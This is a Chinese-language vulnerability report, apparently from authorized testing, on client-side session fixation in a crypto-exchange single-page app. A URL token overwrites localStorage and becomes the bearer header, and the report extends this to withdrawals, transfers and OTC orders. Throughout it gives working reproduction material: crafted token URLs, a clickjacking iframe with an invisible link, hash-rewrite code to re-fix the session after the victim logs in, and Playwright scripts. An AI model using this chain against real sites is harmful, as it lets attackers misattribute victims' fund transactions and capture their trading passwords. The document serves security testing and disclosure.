# SPA URL token → localStorage → authorization: bearer 的客户端会话固定（跨登录可重固定，延伸至资金操作面）

## 一句话
前端把 URL 里的 token 当成登录态来源，无条件落 localStorage 并当鉴权头上送；
验证者用自己的 token 造链接，受害者一打开（或点一下）会话就被固定到验证者账号。
固定之后，受害者在提现/划转/OTC 页面输入的资金参数会一字不差地随该 bearer 提交，
即资金指令在客户端层被归属到验证者账号。
并且固定**不是一次性的**：受害者登录覆盖 token 后，验证者凭保留的标签页句柄或 hash 改写可再次夺回会话。

## 1. 源码判据（零凭据）

先定位路由 chunk（uni-app / Vue 打包后常见 `pages-base-index.<hash>.js`）：

```bash
curl -sk "https://<SPA_HOST>/" | grep -oE '/[^"]*pages-base-index[^"]*\.js' | head
curl -sk "https://<SPA_HOST>/<上一步的 js>" | grep -nE \
  'query\.token|setStorageSync\("token"|authorization:"bearer "|removeStorageSync\("token"'
```

命中三处即成立（原样片段）：

```js
// 路由 created 钩子：无来源/格式/一次性校验
created: function () {
  this.$route.query.token && (
    uni.setStorageSync("token", this.$route.query.token),
    this.getUserInfo()
  )
}

// 统一请求拦截器：localStorage 里的值直接拼成鉴权头
headers: { authorization: "bearer ".concat(o) }

// 失效分支（说明"必须是真 token"这一前提）
case 1003:
  uni.removeStorageSync("token"),
  uni.redirectTo({ url: "/pages/login/index" })
```

其它同族关键词：`getStorageSync("token")`、`Authorization: Bearer`、`uni.setStorageSync('token'`、
`$route.query` / `useRoute().query` / `location.hash` 解析。凡是"登录态只存 localStorage 且可被 URL 覆盖"的 SPA 都可套。

**入口面已核对**：只有 `pages-base-index.<hash>.js` 的 created 钩子消费 query token；
带 `?token=` 打开 `#/pages/index/index`、`#/pages/startPage/index`、`#/pages/login/index` 均不写 localStorage.token（后续请求 auth=null）。
所以固定与重固定都必须落在 `/pages/base/index` 路由上。

## 2. 前置条件

- SPA 有独立路由页在 `created`/`mounted` 里消费 URL token；
- 受害者需**顶层**打开该 URL（直接点链接，或经点击劫持覆盖层导航）；
- 验证者持有自己账号的有效 token（服务端必须接受它，否则只是本地覆盖）；
- 点击劫持触达路径额外需要目标可被跨源 iframe 嵌入（无 X-Frame-Options / CSP frame-ancestors）；
- 登录后重固定还需要：验证者保留目标标签页的 WindowProxy（如 `window.open` 返回的句柄，`closed=false`），或能在受害者标签页内执行一次 hash 改写/导航。

## 3. 复现步骤

### 3.1 直接固定

```
https://<SPA_HOST>/#/pages/base/index?token=<ATTACKER_TOKEN>
```

浏览器回读：

```js
localStorage.getItem('token')                 // 期望 == <ATTACKER_TOKEN>
```

抓包判据（业务 API）：

```http
GET /api/app/user/getUserInfo HTTP/1.1
Host: <API_HOST>
authorization: bearer <ATTACKER_TOKEN>
lang: en
X-Requested-With: XMLHttpRequest
```

随后刷新、回根路径 `https://<SPA_HOST>/#/`、开新标签，token 都应仍在（持久化，非一次性）。

### 3.2 覆写已存在的受害者会话（关键一步）

```js
// 模拟受害者原有会话
localStorage.setItem('token', 'VICTIM_ORIG');
// 再导航到验证者构造的 URL
location.href = 'https://<SPA_HOST>/#/pages/base/index?token=ATTACKER_OVERWRITE';
```

判据：`localStorage.token === 'ATTACKER_OVERWRITE'`，且紧随其后的 getUserInfo 带新值。
只做到"新鲜浏览器能写入"不算固定；能覆盖已有值才算。

### 3.3 阴性对照（必做，防误判）

- `?token=`（空串）→ 不覆写，原值保留；
- 无 token 的普通路径 → 不触碰 token；
- 第三方页面里**隐藏 iframe** 加载 token URL → stock Chrome 存储分区下顶层 localStorage 不出现 token
  （这说明"静默固定"不成立，需要顶层导航/一次点击）。

### 3.4 点击劫持触达（把"需要受害者打开链接"降级为"点一下"）

验证者页（自己可控的 HTTPS 源）：

```html
<iframe src="https://<SPA_HOST>/static/chart_main/static/tv-chart.<hash>.html
             #localserver=1&symbol=BTC%2FUSDT&interval=5&uid=length
             &customCSS=https%3A%2F%2F<VERIFIER>%2Fdisguise.css"
        style="width:100%;height:100%;border:0"></iframe>
<a id="claim"
   href="https://<SPA_HOST>/#/pages/base/index?token=<ATTACKER_TOKEN>"
   style="position:absolute;left:38%;top:62%;width:220px;height:52px;opacity:0">VERIFY ACCOUNT</a>
```

- `uid` 必须用跨源可读的窗口属性名（`length`/`parent`/`top`/`self`/`window`/`closed`/`opener`），
  普通字符串会抛 `SecurityError: Blocked a frame ... from accessing a cross-origin frame`，CSS 不加载；
- 覆盖层坐标对准伪装面板上的按钮；点击是顶层导航（fragment 不发往服务器）。

判据：点击后 `location.href` 变为 token URL，`localStorage.token` 为验证者值，
后续 XHR 带该 bearer，验证者侧收到点击回执。

### 3.5 登录后重固定（本条的增量结论：固定可跨登录恢复）

**先纠正一个容易误判的边界**：受害者正常登录时，登录响应里的新 token **确实会覆盖** localStorage.token，
即"登录即失效"在单次动作上成立（finding#67 的阴性边界）。但这不构成防御：

- 验证者若持有该标签页的 WindowProxy（`window.open` 拿到的句柄，登录后仍 `closed=false`），
  可以对同一标签页做一次导航：

  ```js
  window.__popup.location.href = 'https://<SPA_HOST>/#/pages/base/index?token=<SENTINEL2>';
  ```

- 无需新弹窗，在标签页内改写 hash 同样触发 created 钩子：

  ```js
  location.hash = '#/pages/base/index?token=<SENTINEL2>';
  ```

- 两种方式都会让 `localStorage.token` 重新变成 `<SENTINEL2>`，后续 `GET /user/getUserInfo`、
  `GET /indexList`、`POST /user/createWalletAddress` 立即恢复为 `authorization: bearer <SENTINEL2>`。
- 重固定后的 bearer 对资金面请求同样生效（提现页 `withdrawalRecord/fundAccount/getBank/withdrawalBalance` 全部带哨兵），
  与 §4A 的资金归属劫持连成**持续链**。

实测回读（真实 Chrome 157 + Playwright 1.64，api 域本地伪造）：

| 阶段 | 动作 | localStorage.token / 请求头 |
|---|---|---|
| A | `base/index?token=ZZQA3_FIX_A_e368e7` | LS=e368e7；getUserInfo/indexList/createWalletAddress 均 bearer e368e7 |
| B | 同标签页 `POST /api/app/user/login`（bearer ZZQA3_PRELOGIN_B_cc83d0） | 登录返回 token ZZQ3_LOGIN_NEW_c474d6 → LS 变为 c474d6（覆盖成立） |
| C1 | 句柄 `location.href='...#/pages/base/index?token=ZZQA3_POSTLOGIN_C1_b11c80'` | LS=C1；三个业务请求 header 恢复为 bearer C1；句柄 closed=false |
| C2 | 标签页内 `location.hash='#/pages/base/index?token=ZZQA3_POSTLOGIN_control channel_4086d8'` | LS=control channel；三个业务请求 header 同值 |
| C3 | 句柄整文档导航 `?token=ZZQA3_POSTLOGIN_C3_a0594a` | LS=C3；请求 header C3 |
| D | 重固定后进 `#/pages/assets/draw` | withdrawalRecord/fundAccount/getBank/withdrawalBalance 全部 bearer B3 |

**时序敏感**：曾用固定 7s 等待出现一次假阴性（导航后未覆写）；改为最长约 18s 轮询
localStorage 与拦截请求后，三种重固定变体稳定命中。判阴性必须轮询，不能一次 sleep 定论。

复现骨架（验证者侧保留句柄）：

```python
# 验证者页面内打开，并保留返回的 Page/WindowProxy
popup = page.evaluate_handle("window.open('about:blank','victim')").as_element()  # 或用 context.new_page() 并持有对象
popup.goto(f"{SPA}/#/pages/base/index?token={FIX_A}")
# ……受害者在同一标签页完成登录（真实场景由受害者操作；测试时用自有账号）……
# 登录后重固定（任一）
popup.evaluate(f"location.hash='#/pages/base/index?token={POST_FIX}'")
# 或 popup.goto(f"{SPA}/#/pages/base/index?token={POST_FIX}")
# 轮询判据
for _ in range(36):
    if popup.evaluate("localStorage.getItem('token')") == POST_FIX:
        break
    time.sleep(0.5)
```

## 4. 影响验证（别停在"能写入"）

用被固定的 token 打一个写接口，确认动作落在该身份下，例如创建钱包地址：

```http
POST /api/app/user/createWalletAddress HTTP/1.1
Host: <API_HOST>
authorization: bearer <ATTACKER_TOKEN>
content-type: application/json
```

若返回 200 且产生该账号的地址/记录，说明影响不止于界面展示。
（真实环境中务必用两端都能登录的自有账号互验；他人账号 token 一律不做。）

## 4A. 资金操作面延伸（提现 / 划转 / OTC 挂单）

**核心结论**：受害者在自己页面上输入的资金指令参数，会原样随「被固定的验证者 bearer」提交到后端；
客户端层不存在任何二次确认把提交者身份拉回受害者。因此凡是受害者在本站做的资金动作，
都会记到验证者账号名下（前提：服务端接受该 bearer，见 §6 边界）。

### 4A.1 提现（地址 / 金额 / 交易密码全部来自受害者 UI）

受害者导航：`https://<SPA_HOST>/#/pages/assets/draw`
在 UI 输入：收款地址 `TVICTIM...`、金额 `123.45`、交易密码 `Aa123456`，点 Withdrawal。

实际抓到的请求（token 为验证者哨兵）：

```http
POST /api/app/user/withdraw HTTP/1.1
Host: <API_HOST>
authorization: bearer ZZQ_FUND_SENT_a4093f
content-type: application/json

{"coin_id":1,"amount":"123.45","address":"TVICTIM_RECIPIENT_ADDR_9f3c","addressType":2,"code_type":1,"code":"","password":"Aa123456","bank_id":""}
```

判据：body 里的 address/amount/password 与受害者输入**一字不差**，authorization 为验证者 token。
这意味着受害者的收款地址与交易密码（明文）同时落入验证者会话可观测的请求链。

提现页加载阶段还有一组只读资金接口，同样带哨兵 bearer：
`POST /api/app/user/withdrawalRecord`、`/user/fundAccount`、`/user/getBank`、`/user/withdrawalBalance`。

### 4A.2 划转

受害者导航：`https://<SPA_HOST>/#/pages/transfer/index`，填金额 `77.7`，点 Confirm。

```http
POST /api/app/wallet/transfer HTTP/1.1
Host: <API_HOST>
authorization: bearer ZZQ_FUND_SENT_a4093f
content-type: application/json

{"from_account":1,"to_account":2,"amount":"77.7"}
```

### 4A.3 OTC 挂单（价格 / 数量 / 支付方式来自受害者 UI）

受害者导航：`https://<SPA_HOST>/#/pages/otc/send-ad`，选币种 USDT，填价格 6.99 / 数量 321.5 /
最小 10 / 最大 500 / 备注 UI_NOTE_777，勾选 Alipay/WeChat/Bank Card，点 Release。

```http
POST /api/app/otc/storeEntrust HTTP/1.1
Host: <API_HOST>
authorization: bearer ZZQ_FUND_SENT_e73c97
content-type: application/json

{"virtual_coin":"USDT","side":1,"price":"6.99","amount":"321.5","pay_type":"[\"wechat\",\"bank_card\"]","note":"UI_NOTE_777","min_num":"10","max_num":"500"}
```

### 4A.4 阴性 / 边界（别当结论误用）

- 质押购买：源码存在 `buygoods → POST /pledge/buyProduct`，但页面点 Immediate 时只发出
  `GET /api/app/pledge/product?id=<id>`，并 toast `Please fill in the values within the range`。
  原因是 `maxnum` 做了字符串字典序比较（"1000" vs "66.6"），属**前端校验 bug 阻断**，不是链路不存在；
  数值落在字符串意义上"合法"的区间时可绕过该 toast 继续试。
- `/api/app/otc/storeOrder` 在 77 个 chunk 中未找到调用点，不要把它当成提现/下单入口。
- 若 api 域不在授权范围内：全部响应用 Playwright `ctx.route` 本地伪造，零真实出网，
  结论只能写「客户端链路闭环」，不能写「服务端已记账」。

### 4A.5 抓包脚本骨架（Playwright，真实 Chrome）

```python
import json
from playwright.sync_api import sync_playwright

SPA, TOK = "https://<SPA_HOST>", "ZZQ_FUND_SENT_a4093f"
hits = []

def on_req(r):
    if "/api/app/" in r.url and r.method == "POST":
        hits.append({"url": r.url, "auth": r.headers.get("authorization"), "body": r.post_data})

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome",
                          args=["--no-sandbox", "--no-proxy-server"])
    ctx = b.new_context()
    # out-of-scope 的 api 域一律本地伪造，绝不真实出网
    ctx.route("**/api.bikings.top/**", lambda route: route.fulfill(
        status=200, content_type="application/json",
        body=json.dumps({"code": 200, "data": {}})))
    pg = ctx.new_page()
    pg.on("request", on_req)
    pg.goto(f"{SPA}/#/pages/base/index?token={TOK}", wait_until="load")
    # 之后按 §4A.1–4A.3 操作 UI，最后打印 hits
    b.close()

print(json.dumps(hits, ensure_ascii=False, indent=2))
```

判据：hits 中每个资金接口的 `auth` 都是 `bearer <TOK>`，`body` 与 UI 输入一致。

## 5. 失败常见原因

| 现象 | 原因 |
|---|---|
| iframe 里 localStorage 有 token，顶层没有 | Chrome 存储分区，隐藏 iframe 无法静默写顶层；改顶层导航/点击 |
| 写入后立刻被清、跳登录 | token 已失效/被服务端判非法（本类实现常见 `code 1003` 清 storage 跳 `/pages/login/index`） |
| 服务端日志里看不到 token | 参数在 hash fragment，浏览器不发往服务器 |
| 受害者登录后固定失效 | 登录响应覆盖了 token——**但这不是防御**：保留句柄导航或改写 hash 指向 `base/index?token=` 即可重固定；只有服务端 token 一次性/绑定 IP+UA/nonce 才真正阻断 |
| 句柄导航后没覆写 | 页面 created 钩子执行时序未到；轮询最长 ~18s，不要一次 sleep 判阴性；确认导航目标是 `/pages/base/index` 而不是其它路由 |
| 自己构造的 token 被接受但请求 401 | 服务端另有会话绑定（设备号、签名、cookie），token 不是唯一凭据 |
| 点击劫持点不中 | iframe 有 XFO/CSP frame-ancestors；或 uid 不是跨源可读属性导致伪装 CSS 未生效 |
| 点提交只有 GET、没有资金 POST | 前端校验先拦（如字符串数值比较 bug），或按钮绑定的不是资金接口；先看 toast 文案 |

## 6. 边界与定级口径

- 客户端无条件写入 + 持久 + 作为唯一鉴权载体 ⇒ 客户端会话固定成立；
- 固定可跨登录恢复（句柄/hash 重固定）⇒ 影响窗口是"受害者在站内的整个会话期"，不是登录前的一瞬；
- 服务端是否接受"任意/他人 token"必须单独实测，不能用前端行为代替；
- 资金面（提现/划转/OTC）链路已证明参数随固定 bearer 提交，但**服务端记账与否未验**时，
  只能按「客户端会话固定 + 资金指令归属错位」定级，不能宣称已实际转移资金；
- 若服务端会话与 token 解绑（如另有 cookie/设备绑定），影响降级为登录态混淆/钓鱼；
- 有 XFO/CSP 时点击劫持链断裂，退化为"需要受害者主动打开链接"。

## 7. 最小验证脚本（Playwright，改常量即可）

```python
from playwright.sync_api import sync_playwright

SPA = "https://<SPA_HOST>"
TOK = "<ATTACKER_TOKEN>"

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome",
                          args=["--no-sandbox", "--no-proxy-server"])
    pg = b.new_context().new_page()
    seen = []
    pg.on("request", lambda r: seen.append((r.url, r.headers.get("authorization"))))

    # 1) 先种受害者原值
    pg.goto(SPA + "/#/", wait_until="load")
    pg.evaluate("localStorage.setItem('token','VICTIM_ORIG')")

    # 2) 顶层进 token URL
    pg.goto(f"{SPA}/#/pages/base/index?token={TOK}", wait_until="load")
    pg.wait_for_timeout(3000)

    print("token_after:", pg.evaluate("localStorage.getItem('token')"))
    print("auth_headers:", [h for u, h in seen if h])
    print("open:", pg.evaluate("location.href"))
    b.close()
```

判据输出：`token_after == TOK`、`auth_headers` 含 `bearer <TOK>`。